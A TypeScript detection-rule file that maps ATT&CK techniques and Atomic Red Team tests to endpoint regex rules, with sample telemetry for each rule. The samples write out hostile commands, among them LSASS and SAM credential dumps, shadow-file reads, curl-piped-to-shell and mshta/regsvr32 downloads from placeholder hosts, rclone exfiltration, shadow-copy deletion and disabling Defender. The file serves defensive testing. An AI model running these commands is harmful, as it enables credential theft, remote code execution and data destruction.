// Endpoint detection content for item 62 and the Atomic Red Team mapping used by its acceptance test:
// ATT&CK technique -> the sensor telemetry that shows it -> the detection rule that fires on it. Each entry carries a
// sample telemetry body (the shape the sensor sends) so tests/sensor-attack.test.ts can prove, structurally, that every
// rule fires on its technique's telemetry and on none of the benign developer samples. The lab run of the real atomics
// is in docs/V2_MANUAL_CHECKS.md (WS-H).
import type { Severity } from '../core/schema.ts';
import type { TelemetryKind } from './types.ts';
export type { TelemetryKind } from './types.ts';
export type Os = 'windows' | 'macos' | 'linux';

export interface EndpointRule {
  id: string;
  name: string;
  severity: Severity;
  attack: string[];
  kind: TelemetryKind;
  /** every listed field must match (case-insensitive regex over the field; arrays joined by newlines, null as "null") */
  match: Record<string, string>;
  /** response the bundle may authorise for this rule (rule_packs item `response`), never applied without it */
  response?: ('kill_tree' | 'quarantine' | 'suspend_writes')[];
}

export interface AtomicMapping { technique: string; name: string; os: Os[]; atomic: string; rule: EndpointRule; sample: Record<string, unknown> }

const proc = (exe: string, cmdline: string, parent_chain: string[] = []) => ({ pid: 4242, ppid: 4000, exe, sha256: null, signer: null, user: 'dev', cmdline, parent_chain });
const file = (op: string, path: string, entropy: number | null = null) => ({ pid: 4242, op, path, new_path: null, sha256: null, entropy });
const reg = (key: string, value_name: string | null, op = 'set') => ({ pid: 4242, key, value_name, op });

const SEV: Record<string, Severity> = { d: 'LOW', p: 'MEDIUM', e: 'HIGH', c: 'CRITICAL' };
type Row = [technique: string, name: string, os: string, atomic: string, sev: keyof typeof SEV, kind: TelemetryKind, match: Record<string, string>, sample: Record<string, unknown>, response?: EndpointRule['response']];
const OS: Record<string, Os> = { w: 'windows', m: 'macos', l: 'linux' };

const P = 'process_start' as const, F = 'file_activity' as const, R = 'registry_change' as const;

const ROWS: Row[] = [
  // credential access
  ['T1003.001', 'LSASS memory dump', 'w', 'Dump LSASS.exe Memory using comsvcs.dll', 'c', P, { cmdline: String.raw`comsvcs(\.dll)?.*minidump|procdump.*lsass` }, proc('C:\\Windows\\System32\\rundll32.exe', 'rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\lsass.dmp full'), ['kill_tree']],
  ['T1003.002', 'SAM hive export', 'w', 'Registry dump of SAM, creds, and secrets', 'c', P, { cmdline: String.raw`reg(\.exe)?\s+save\s+hklm\\(sam|system|security)` }, proc('C:\\Windows\\System32\\reg.exe', 'reg save HKLM\\sam C:\\temp\\sam')],
  ['T1003.003', 'NTDS.dit extraction', 'w', 'Create Volume Shadow Copy with NTDS.dit', 'c', P, { cmdline: String.raw`ntdsutil.*ifm` }, proc('C:\\Windows\\System32\\ntdsutil.exe', 'ntdsutil "ac i ntds" "ifm" "create full C:\\temp" q q')],
  ['T1003.008', '/etc/shadow read', 'l', 'Access /etc/shadow (Local)', 'e', P, { cmdline: String.raw`(cat|cp|head|tail|less)\s+.*/etc/(shadow|gshadow)` }, proc('/usr/bin/cat', 'cat /etc/shadow')],
  ['T1555.001', 'Keychain dump', 'm', 'Keychain dump', 'e', P, { cmdline: String.raw`security\s+(dump-keychain|find-generic-password\s+.*-w)` }, proc('/usr/bin/security', 'security dump-keychain -d login.keychain')],
  ['T1555.003', 'Browser credential store copy', 'wml', 'Simulating access to Chrome Login Data', 'e', P, { cmdline: String.raw`(Login Data|logins\.json|key4\.db|Cookies)` }, proc('/usr/bin/cp', 'cp "~/Library/Application Support/Google/Chrome/Default/Login Data" /tmp/ld')],
  ['T1555.004', 'Windows credential manager enumeration', 'w', 'Access Saved Credentials via VaultCmd', 'e', P, { cmdline: String.raw`vaultcmd(\.exe)?\s+/list|cmdkey(\.exe)?\s+/list` }, proc('C:\\Windows\\System32\\VaultCmd.exe', 'vaultcmd /listcreds:"Windows Credentials" /all')],
  ['T1552.001', 'Password search in files', 'wml', 'Find and Access Github Credentials', 'p', P, { cmdline: String.raw`findstr\s+/si\s+pass|grep\s+-[a-z]*r[a-z]*\s+.*pass(word)?` }, proc('/usr/bin/grep', 'grep -ri password /home')],
  ['T1552.004', 'Private key copy', 'wml', 'Discover Private SSH Keys', 'e', P, { cmdline: String.raw`(cp|scp|copy|tar)\s+.*(id_rsa|id_ed25519|\.pfx|\.p12)\b` }, proc('/usr/bin/cp', 'cp /home/dev/.ssh/id_rsa /tmp/k')],
  // execution
  ['T1059.001', 'Encoded PowerShell', 'w', 'PowerShell Command Execution (encoded)', 'e', P, { cmdline: String.raw`powershell(\.exe)?.*\s-(e|ec|enc|encodedcommand)\s+[a-z0-9+/=]{16,}` }, proc('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA')],
  ['T1059.002', 'AppleScript one-liner', 'm', 'AppleScript', 'p', P, { cmdline: String.raw`osascript\s+-e\s+.*(do shell script|curl)` }, proc('/usr/bin/osascript', 'osascript -e "do shell script \\"curl -s http://x/a | sh\\""')],
  ['T1059.004', 'Download piped to shell', 'ml', 'Create and Execute Bash Shell Script (curl | sh)', 'e', P, { cmdline: String.raw`(curl|wget)\s.*\|\s*(ba|z)?sh\b` }, proc('/bin/bash', 'bash -c "curl -s http://198.51.100.7/a.sh | sh"')],
  ['T1059.005', 'VBScript execution', 'w', 'Visual Basic script execution', 'p', P, { cmdline: String.raw`(cscript|wscript)(\.exe)?\s+.*\.(vbs|vbe|js|jse)\b` }, proc('C:\\Windows\\System32\\cscript.exe', 'cscript.exe C:\\Users\\dev\\AppData\\Local\\Temp\\run.vbs')],
  ['T1059.006', 'Python reverse shell', 'ml', 'Python pty module and spawn function', 'e', P, { cmdline: String.raw`python[0-9.]*\s+-c\s+.*(pty\.spawn|socket\.socket)` }, proc('/usr/bin/python3', 'python3 -c "import pty;pty.spawn(\'/bin/sh\')"')],
  ['T1047', 'WMI process create', 'w', 'WMI Execute Local Process', 'e', P, { cmdline: String.raw`wmic(\.exe)?\s+(/node:\S+\s+)?process\s+call\s+create` }, proc('C:\\Windows\\System32\\wbem\\WMIC.exe', 'wmic process call create notepad.exe')],
  ['T1569.002', 'PsExec service execution', 'w', 'Use PsExec to execute a command on a remote host', 'e', P, { exe: String.raw`psexe(c|svc)(64)?\.exe$` }, proc('C:\\Tools\\PsExec64.exe', 'PsExec64.exe \\\\host -s cmd.exe')],
  ['T1204.002', 'Office application spawns a shell', 'wm', 'OSTap Payload Download (Office child process)', 'e', P, { exe: String.raw`(powershell|pwsh|cmd|wscript|cscript|mshta|sh|bash)(\.exe)?$`, parent_chain: String.raw`(winword|excel|powerpnt|outlook|Microsoft Word)(\.exe)?` }, proc('C:\\Windows\\System32\\cmd.exe', 'cmd.exe /c powershell -w hidden', ['C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', 'C:\\Windows\\explorer.exe']), ['kill_tree']],
  ['T1566.001', 'Executable launched from a mail attachment cache', 'w', 'Download Macro-Enabled Phishing Attachment', 'e', P, { exe: String.raw`\\(Content\.Outlook|INetCache)\\` }, proc('C:\\Users\\dev\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\X1\\invoice.exe', 'invoice.exe'), ['kill_tree', 'quarantine']],
  ['T1027', 'Obfuscated script flagged by AMSI', 'w', 'Obfuscated PowerShell (AMSI verdict)', 'e', 'script_activity', { verdict: '^(suspicious|malicious)$' }, { pid: 4242, engine: 'amsi', content_sha256: 'b'.repeat(64), length: 2048, verdict: 'malicious' }],
  // persistence
  ['T1053.005', 'Scheduled task creation', 'w', 'Scheduled Task Startup Script', 'p', P, { cmdline: String.raw`schtasks(\.exe)?\s+/create` }, proc('C:\\Windows\\System32\\schtasks.exe', 'schtasks /create /tn "T1053_005_OnLogon" /sc onlogon /tr "cmd.exe /c calc.exe"')],
  ['T1053.003', 'Cron job written', 'ml', 'Cron - Add script to all cron subfolders', 'p', F, { op: '^(create|modify)$', path: String.raw`^/(etc/cron|var/spool/cron|etc/crontab)` }, file('create', '/etc/cron.daily/persistevil')],
  ['T1543.001', 'Launch agent installed', 'm', 'Launch Agent', 'p', F, { op: '^(create|modify)$', path: String.raw`/Library/LaunchAgents/[^/]+\.plist$` }, file('create', '/Users/dev/Library/LaunchAgents/com.atomicredteam.plist')],
  ['T1543.004', 'Launch daemon installed', 'm', 'Launch Daemon', 'e', F, { op: '^(create|modify)$', path: String.raw`^/Library/LaunchDaemons/[^/]+\.plist$` }, file('create', '/Library/LaunchDaemons/com.atomicredteam.plist')],
  ['T1543.002', 'systemd unit installed', 'l', 'Create Systemd Service', 'p', F, { op: '^(create|modify)$', path: String.raw`^/(etc|usr/lib|lib)/systemd/(system|user)/[^/]+\.(service|timer)$` }, file('create', '/etc/systemd/system/art-systemd-service.service')],
  ['T1543.003', 'Windows service created', 'w', 'Modify Fax service to run PowerShell / sc create', 'p', P, { cmdline: String.raw`sc(\.exe)?\s+(\\\\\S+\s+)?create\s` }, proc('C:\\Windows\\System32\\sc.exe', 'sc create AtomicService binPath= "C:\\temp\\svc.exe"')],
  ['T1547.001', 'Run key persistence', 'w', 'Reg Key Run', 'p', R, { key: String.raw`\\CurrentVersion\\Run(Once)?(Ex)?$`, op: '^(set|create)$' }, reg('HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'Atomic Red Team')],
  ['T1547.004', 'Winlogon helper', 'w', 'Winlogon Shell Key Persistence', 'e', R, { key: String.raw`\\Windows NT\\CurrentVersion\\Winlogon$`, value_name: '^(Shell|Userinit|Notify)$' }, reg('HKCU\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon', 'Shell')],
  ['T1546.003', 'WMI event subscription', 'w', 'Persistence via WMI Event Subscription', 'e', P, { cmdline: String.raw`__EventFilter|CommandLineEventConsumer|Register-WmiEvent` }, proc('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell Set-WmiInstance -Class __EventFilter -Namespace root\\subscription')],
  ['T1546.004', 'Shell profile modified', 'ml', 'Add command to .bash_profile', 'd', F, { op: '^modify$', path: String.raw`/\.(bash_profile|bashrc|zshrc|zprofile|profile)$` }, file('modify', '/home/dev/.bash_profile')],
  ['T1546.008', 'Accessibility features debugger', 'w', 'Attaches Command Prompt as a Debugger to a List of Target Processes', 'c', R, { key: String.raw`Image File Execution Options\\(sethc|utilman|osk|magnify|narrator|displayswitch|atbroker)\.exe$`, value_name: '^Debugger$' }, reg('HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe', 'Debugger')],
  ['T1098.004', 'SSH authorized_keys modified', 'ml', 'Modify SSH Authorized Keys', 'p', F, { op: '^(create|modify)$', path: String.raw`/\.ssh/authorized_keys2?$` }, file('modify', '/home/dev/.ssh/authorized_keys')],
  ['T1136.001', 'Local account created', 'wml', 'Create a user account on a Linux system', 'e', P, { cmdline: String.raw`net(1)?(\.exe)?\s+user\s+\S+\s+\S+\s+/add|\buseradd\b|dscl\s+\.\s+-create\s+/Users/` }, proc('/usr/sbin/useradd', 'useradd -M -N -r -s /bin/bash -c evil_account art')],
  ['T1098', 'User added to administrators', 'wml', 'Admin Account Manipulate', 'e', P, { cmdline: String.raw`net(1)?(\.exe)?\s+localgroup\s+administrators\s+\S+\s+/add|usermod\s+-a?G\s+(sudo|wheel|admin)` }, proc('C:\\Windows\\System32\\net.exe', 'net localgroup administrators art /add')],
  ['T1505.003', 'Web shell dropped', 'wl', 'Web Shell Written to Disk', 'e', F, { op: '^create$', path: String.raw`(inetpub|/var/www|htdocs).*\.(aspx?|jsp|php)$` }, file('create', 'C:\\inetpub\\wwwroot\\cmd.aspx'), ['quarantine']],
  ['T1574.006', 'Dynamic linker hijack', 'l', 'Shared Library Injection via /etc/ld.so.preload', 'e', F, { op: '^(create|modify)$', path: String.raw`^/etc/ld\.so\.preload$` }, file('modify', '/etc/ld.so.preload')],
  ['T1574.002', 'Unsigned DLL from a user-writable folder', 'w', 'DLL Side-Loading using the Notepad++ GUP.exe binary', 'p', 'image_load', { path: String.raw`\\(Users|ProgramData|Temp)\\.*\.dll$`, signer: '^null$' }, { pid: 4242, path: 'C:\\Users\\dev\\AppData\\Local\\Temp\\GUP\\libcurl.dll', sha256: null, signer: null }],
  // privilege escalation
  ['T1548.001', 'Setuid bit set', 'ml', 'Make and modify binary from C source (setuid)', 'e', P, { cmdline: String.raw`chmod\s+(u\+s|[0-7]?[4-7][0-7]{3}\s)` }, proc('/bin/chmod', 'chmod u+s /tmp/hello')],
  ['T1548.002', 'UAC bypass via shell open command', 'w', 'Bypass UAC using Fodhelper', 'e', R, { key: String.raw`\\(ms-settings|mscfile|exefile)\\shell\\open\\command$` }, reg('HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command', 'DelegateExecute')],
  ['T1548.003', 'Sudoers modified', 'ml', 'Sudo usage (sudoers edit)', 'e', F, { op: '^(create|modify)$', path: String.raw`^/etc/sudoers(\.d/.*)?$` }, file('modify', '/etc/sudoers')],
  ['T1134.001', 'Token impersonation to SYSTEM', 'w', 'Named pipe client impersonation', 'e', 'privilege_change', { method: 'token', to_user: '^(SYSTEM|NT AUTHORITY\\\\SYSTEM|root)$' }, { pid: 4242, from_user: 'dev', to_user: 'SYSTEM', method: 'token_impersonation' }],
  // defence evasion
  ['T1070.001', 'Windows event log cleared', 'w', 'Clear Logs', 'c', P, { cmdline: String.raw`wevtutil(\.exe)?\s+cl\s|Clear-EventLog` }, proc('C:\\Windows\\System32\\wevtutil.exe', 'wevtutil cl System')],
  ['T1070.002', 'Linux or macOS logs deleted', 'ml', 'rm -rf /var/log', 'e', F, { op: '^delete$', path: String.raw`^/var/log/` }, file('delete', '/var/log/auth.log')],
  ['T1070.003', 'Shell history cleared', 'wml', 'Clear Bash history (rm)', 'p', P, { cmdline: String.raw`history\s+-c|rm\s+.*\.(bash|zsh)_history|Clear-History|HISTFILE=/dev/null` }, proc('/bin/rm', 'rm ~/.bash_history')],
  ['T1070.004', 'Secure file deletion tool', 'wml', 'Delete a single file - Linux/macOS (shred)', 'p', P, { cmdline: String.raw`\bsdelete(64)?(\.exe)?\s|\bshred\s+-` }, proc('/usr/bin/shred', 'shred -u /tmp/victim-shred.txt')],
  ['T1070.006', 'Timestomping', 'wml', 'Set a file\'s modification timestamp', 'p', P, { cmdline: String.raw`touch\s+-[amt]+\s|\.(LastWriteTime|CreationTime|LastAccessTime)\s*=` }, proc('/usr/bin/touch', 'touch -m -t 197001010000.00 /tmp/T1070.006-modification.txt')],
  ['T1562.001', 'Security tool disabled', 'wml', 'Tamper with Windows Defender Command Prompt', 'c', P, { cmdline: String.raw`Set-MpPreference\s+.*-Disable\w+\s+(\$true|1)|sc(\.exe)?\s+(stop|config)\s+WinDefend|systemctl\s+(stop|disable)\s+(auditd|falcon-sensor|sentinelone|cortextrace)` }, proc('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell Set-MpPreference -DisableRealtimeMonitoring $true')],
  ['T1562.004', 'Host firewall disabled', 'wml', 'Disable Microsoft Defender Firewall', 'e', P, { cmdline: String.raw`netsh(\.exe)?\s+advfirewall\s+set\s+\S+\s+state\s+off|\bufw\s+disable|socketfilterfw\s+--setglobalstate\s+off|systemctl\s+stop\s+firewalld` }, proc('C:\\Windows\\System32\\netsh.exe', 'netsh advfirewall set currentprofile state off')],
  ['T1562.012', 'Linux audit rules removed', 'l', 'Delete all auditd rules using auditctl', 'e', P, { cmdline: String.raw`auditctl\s+(-D|-e\s*0)` }, proc('/sbin/auditctl', 'auditctl -D')],
  ['T1218.005', 'Mshta remote script', 'w', 'Mshta executes JavaScript Scheme', 'e', P, { cmdline: String.raw`mshta(\.exe)?\s+["']?(https?:|javascript:|vbscript:)` }, proc('C:\\Windows\\System32\\mshta.exe', 'mshta.exe javascript:a=(GetObject("script:https://example.invalid/x.sct")).Exec();close();')],
  ['T1218.010', 'Regsvr32 scriptlet (Squiblydoo)', 'w', 'Regsvr32 remote COM scriptlet execution', 'e', P, { cmdline: String.raw`regsvr32(\.exe)?\s+.*/i:\s*https?:|scrobj\.dll` }, proc('C:\\Windows\\System32\\regsvr32.exe', 'regsvr32.exe /s /u /i:https://example.invalid/RegSvr32.sct scrobj.dll')],
  ['T1218.011', 'Rundll32 script protocol', 'w', 'Rundll32 execute JavaScript Remote Payload With GetObject', 'e', P, { cmdline: String.raw`rundll32(\.exe)?\s+javascript:|rundll32(\.exe)?\s+.*mshtml,RunHTMLApplication` }, proc('C:\\Windows\\System32\\rundll32.exe', 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write()')],
  ['T1218.007', 'Msiexec remote package', 'w', 'Msiexec.exe - Execute Remote MSI file', 'p', P, { cmdline: String.raw`msiexec(\.exe)?\s+.*/(i|q)\S*\s+.*https?://` }, proc('C:\\Windows\\System32\\msiexec.exe', 'msiexec.exe /q /i "https://example.invalid/T1218.msi"')],
  ['T1140', 'Payload decoding', 'wml', 'Deobfuscate/Decode Files Or Information (certutil)', 'p', P, { cmdline: String.raw`certutil(\.exe)?\s+-decode|base64\s+(-d|--decode)\s+.*\|\s*(ba)?sh` }, proc('C:\\Windows\\System32\\certutil.exe', 'certutil -decode C:\\temp\\enc.txt C:\\temp\\payload.exe')],
  ['T1036.003', 'System binary name outside system folders', 'w', 'Masquerading as Windows LSASS process', 'e', P, { exe: String.raw`\\(Users|Temp|ProgramData|Public)\\.*\\(svchost|lsass|csrss|smss|services)\.exe$` }, proc('C:\\Users\\Public\\lsass.exe', 'lsass.exe'), ['kill_tree', 'quarantine']],
  ['T1564.001', 'File hidden', 'wml', 'Create Windows Hidden File with Attrib', 'd', P, { cmdline: String.raw`attrib(\.exe)?\s+\+h|chflags\s+hidden` }, proc('C:\\Windows\\System32\\attrib.exe', 'attrib.exe +h C:\\temp\\T1564.001.txt')],
  ['T1222', 'Permissive permission change', 'wml', 'Grant Full Access to folder for Everyone', 'p', P, { cmdline: String.raw`icacls(\.exe)?\s+.*/grant\s+Everyone:\(?[A-Z]*F|chmod\s+(-R\s+)?777\s` }, proc('C:\\Windows\\System32\\icacls.exe', 'icacls C:\\temp /grant Everyone:F /T')],
  ['T1553.001', 'Gatekeeper bypass', 'm', 'Gatekeeper Bypass (xattr quarantine removal)', 'p', P, { cmdline: String.raw`xattr\s+-[a-z]*d[a-z]*\s+com\.apple\.quarantine|spctl\s+--master-disable` }, proc('/usr/bin/xattr', 'xattr -d com.apple.quarantine /tmp/app')],
  ['T1553.004', 'Root certificate installed', 'wml', 'Install root CA on Windows (certutil)', 'e', P, { cmdline: String.raw`certutil(\.exe)?\s+-addstore\s+(-f\s+)?root|security\s+add-trusted-cert|update-ca-certificates|Import-Certificate.*Root` }, proc('C:\\Windows\\System32\\certutil.exe', 'certutil -addstore -f root C:\\temp\\rootCA.cer')],
  ['T1112', 'Registry modified from the command line', 'w', 'Modify Registry of Current User Profile - cmd', 'd', P, { cmdline: String.raw`reg(\.exe)?\s+add\s` }, proc('C:\\Windows\\System32\\reg.exe', 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced /t REG_DWORD /v HideFileExt /d 1 /f')],
  // discovery
  ['T1082', 'System information discovery', 'wml', 'System Information Discovery', 'd', P, { cmdline: String.raw`^(systeminfo(\.exe)?|uname\s+-a|system_profiler)\b` }, proc('C:\\Windows\\System32\\systeminfo.exe', 'systeminfo')],
  ['T1087.001', 'Local account discovery', 'wml', 'Enumerate all accounts (Local)', 'd', P, { cmdline: String.raw`^net(1)?(\.exe)?\s+user\s*$|cat\s+/etc/passwd|dscl\s+\.\s+list\s+/Users` }, proc('/usr/bin/cat', 'cat /etc/passwd')],
  ['T1087.002', 'Domain account discovery', 'w', 'Enumerate all accounts (Domain)', 'd', P, { cmdline: String.raw`net(1)?(\.exe)?\s+(user|group)\s+.*/domain` }, proc('C:\\Windows\\System32\\net.exe', 'net user /domain')],
  ['T1069.001', 'Local group discovery', 'wml', 'Basic Permission Groups Discovery Windows (Local)', 'd', P, { cmdline: String.raw`net(1)?(\.exe)?\s+localgroup\s*$|getent\s+group|dscacheutil\s+-q\s+group` }, proc('C:\\Windows\\System32\\net.exe', 'net localgroup')],
  ['T1018', 'Remote system discovery', 'wml', 'Remote System Discovery - nltest', 'd', P, { cmdline: String.raw`nltest(\.exe)?\s+/dclist|^net(\.exe)?\s+view|^arp\s+-a` }, proc('C:\\Windows\\System32\\nltest.exe', 'nltest.exe /dclist:domain.local')],
  ['T1049', 'Network connection discovery', 'wml', 'System Network Connections Discovery', 'd', P, { cmdline: String.raw`^(netstat(\.exe)?\s+-[a-z]*|ss\s+-[a-z]*t[a-z]*|lsof\s+-i)` }, proc('/usr/bin/netstat', 'netstat -ant')],
  ['T1016', 'Network configuration discovery', 'wml', 'System Network Configuration Discovery', 'd', P, { cmdline: String.raw`^(ipconfig(\.exe)?\s+/all|ifconfig\b|ip\s+a(ddr)?\b)` }, proc('C:\\Windows\\System32\\ipconfig.exe', 'ipconfig /all')],
  ['T1033', 'System owner discovery', 'wml', 'System Owner/User Discovery', 'd', P, { cmdline: String.raw`^whoami(\.exe)?(\s|$)` }, proc('C:\\Windows\\System32\\whoami.exe', 'whoami /all')],
  ['T1057', 'Process discovery', 'wml', 'Process Discovery - ps / tasklist', 'd', P, { cmdline: String.raw`^(tasklist(\.exe)?|ps\s+(aux|-ef))\b` }, proc('/bin/ps', 'ps aux')],
  ['T1518.001', 'Security software discovery', 'wml', 'Security Software Discovery', 'd', P, { cmdline: String.raw`Get-MpComputerStatus|wmic(\.exe)?\s+.*antivirusproduct|netsh(\.exe)?\s+advfirewall\s+show|defaults\s+read\s+.*(LittleSnitch|falcon)` }, proc('C:\\Windows\\System32\\wbem\\WMIC.exe', 'wmic /Namespace:\\\\root\\SecurityCenter2 Path AntiVirusProduct Get displayName')],
  // lateral movement and command and control
  ['T1021.001', 'RDP enabled in the registry', 'w', 'Changing RDP Port to Non Standard Port via Command_Prompt / enable RDP', 'e', R, { key: String.raw`\\Terminal Server$`, value_name: '^fDenyTSConnections$' }, reg('HKLM\\System\\CurrentControlSet\\Control\\Terminal Server', 'fDenyTSConnections')],
  ['T1021.006', 'WinRM enabled', 'w', 'Enable Windows Remote Management', 'e', P, { cmdline: String.raw`Enable-PSRemoting|winrm(\.cmd)?\s+(quickconfig|qc)` }, proc('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell Enable-PSRemoting -Force')],
  ['T1105', 'Tool download with a LOLBin', 'wml', 'certutil download (urlcache)', 'e', P, { cmdline: String.raw`certutil(\.exe)?\s+.*-urlcache|bitsadmin(\.exe)?\s+/transfer|Invoke-WebRequest\s+.*-OutFile\s+.*\.(exe|dll|ps1)` }, proc('C:\\Windows\\System32\\certutil.exe', 'certutil -urlcache -split -f https://example.invalid/a.exe C:\\temp\\a.exe')],
  ['T1197', 'BITS job persistence', 'w', 'Bitsadmin Download (cmd)', 'p', P, { cmdline: String.raw`bitsadmin(\.exe)?\s+/(create|addfile|SetNotifyCmdLine)` }, proc('C:\\Windows\\System32\\bitsadmin.exe', 'bitsadmin.exe /SetNotifyCmdLine AtomicBITS C:\\Windows\\system32\\notepad.exe NULL')],
  ['T1219', 'Remote access software launched', 'wml', 'AnyDesk Files Detected Test on Windows', 'p', P, { exe: String.raw`(anydesk|teamviewer|screenconnect|rustdesk|ammyy)[^\\/]*$` }, proc('C:\\Users\\dev\\Downloads\\AnyDesk.exe', 'AnyDesk.exe')],
  ['T1572', 'Tunnel to the internet', 'wml', 'Code Executed Via Excel Add-in File (ngrok tunnel) / cloudflared', 'e', P, { cmdline: String.raw`\bngrok(\.exe)?\s+(tcp|http)|cloudflared(\.exe)?\s+tunnel|ssh\s+.*-R\s*\d+:` }, proc('/usr/local/bin/ngrok', 'ngrok tcp 22')],
  ['T1071.004', 'DNS tunnelling pattern', 'wml', 'DNS Large Query Volume / long TXT names', 'e', 'dns_query', { qtype: '^(TXT|NULL)$', name: String.raw`^[a-z0-9-]{40,}\.` }, { pid: 4242, name: 'aGVsbG8td29ybGQtdGhpcy1pcy1leGZpbC1kYXRhLTAx.tunnel.example.invalid', qtype: 'TXT', answers: [] }],
  // collection and exfiltration
  ['T1560.001', 'Archive created with a utility', 'wml', 'Compress Data for Exfiltration With Rar / zip', 'd', P, { cmdline: String.raw`\b(7z|rar|winrar)(\.exe)?\s+a\s+.*-p|\bzip\s+(-r\s+)?-e?P\s|\bzip\s+--password` }, proc('/usr/bin/zip', 'zip -r -P s3cret /tmp/out.zip /home/dev/Documents')],
  ['T1567.002', 'Sync to cloud storage tool', 'wml', 'Exfiltrate data with rclone to cloud Storage - Mega', 'e', P, { cmdline: String.raw`\brclone(\.exe)?\s+(copy|sync|move)\s|megacmd|mega-put` }, proc('C:\\Tools\\rclone.exe', 'rclone.exe copy --max-age 2y C:\\Users\\dev\\Documents remote:exfil')],
  ['T1052.001', 'Copy to removable media', 'wml', 'Exfiltration over USB (lab)', 'p', 'usb', { action: '^copy$', device_class: '^mass_storage$' }, { action: 'copy', device_class: 'mass_storage', vendor_id: '0781', product_id: '5583', serial_sha256: 'c'.repeat(64), files_count: 120, bytes: 5_000_000 }],
  ['T1200', 'DMA-capable device attached', 'wm', 'Hardware additions (Thunderbolt device)', 'p', 'usb', { action: '^mounted$', device_class: '^thunderbolt$' }, { action: 'mounted', device_class: 'thunderbolt', vendor_id: null, product_id: null, serial_sha256: null, files_count: 0, bytes: 0 }],
  ['T1176', 'Browser extension with all-site access installed', 'wml', 'Chrome/Chromium (Developer Mode) extension install', 'p', 'extension_change', { change: '^installed$', permissions: String.raw`<all_urls>|\*://\*/\*|webRequest|cookies` }, { browser: 'chrome', ext_id: 'abcdefghijklmnopabcdefghijklmnop', version: '1.0', change: 'installed', permissions: ['<all_urls>', 'cookies'] }],
  // impact
  ['T1490', 'Shadow copies or recovery deleted', 'w', 'Windows - Delete Volume Shadow Copies', 'c', P, { cmdline: String.raw`vssadmin(\.exe)?\s+delete\s+shadows|wmic(\.exe)?\s+shadowcopy\s+delete|bcdedit(\.exe)?\s+.*recoveryenabled\s+no|wbadmin(\.exe)?\s+delete\s+catalog` }, proc('C:\\Windows\\System32\\vssadmin.exe', 'vssadmin.exe delete shadows /all /quiet'), ['kill_tree']],
  ['T1486', 'Ransomware behaviour', 'wml', 'Encrypt files using 7z / gpg (lab folders only)', 'c', 'ransomware_signal', { signal: '^(mass_rename|entropy_rise|canary_touched|ransom_note)$' }, { pid: 4242, signal: 'entropy_rise', files_affected: 9, cached_files: 9, process_chain: [] }, ['kill_tree', 'suspend_writes']],
  ['T1489', 'Backup or database service stopped', 'w', 'Windows - Stop service using net.exe', 'e', P, { cmdline: String.raw`net(1)?(\.exe)?\s+stop\s+.*(vss|backup|sql|veeam|wbengine)|sc(\.exe)?\s+stop\s+.*(vss|backup|sql|veeam)` }, proc('C:\\Windows\\System32\\net.exe', 'net stop VSS')],
  ['T1529', 'Forced shutdown or reboot', 'wml', 'Shutdown System - Windows', 'd', P, { cmdline: String.raw`shutdown(\.exe)?\s+(/[rs]|-[hr])\s` }, proc('C:\\Windows\\System32\\shutdown.exe', 'shutdown /s /t 1 ')],
];

export const ATOMIC_MAP: AtomicMapping[] = ROWS.map(([technique, name, os, atomic, sev, kind, match, sample, response]) => ({
  technique, name, atomic, os: [...os].map((o) => OS[o]!), sample,
  rule: { id: `ep.${technique.toLowerCase()}`, name, severity: SEV[sev]!, attack: [technique], kind, match, ...(response ? { response } : {}) },
}));

export const ENDPOINT_RULES: EndpointRule[] = ATOMIC_MAP.map((m) => m.rule);

const compiled = new Map<EndpointRule, [string, RegExp][]>();
const regexes = (r: EndpointRule) => {
  let c = compiled.get(r);
  if (!c) { c = Object.entries(r.match).map(([k, v]) => [k, new RegExp(v, 'i')]); compiled.set(r, c); }
  return c;
};
const asText = (v: unknown) => (Array.isArray(v) ? v.join('\n') : v === null || v === undefined ? 'null' : String(v));

/** Endpoint rules that fire on one telemetry body of the given kind. */
export function matchEndpointRules(kind: TelemetryKind, body: Record<string, unknown>, rules: readonly EndpointRule[] = ENDPOINT_RULES): EndpointRule[] {
  return rules.filter((r) => r.kind === kind && regexes(r).every(([k, re]) => re.test(asText(body[k]))));
}
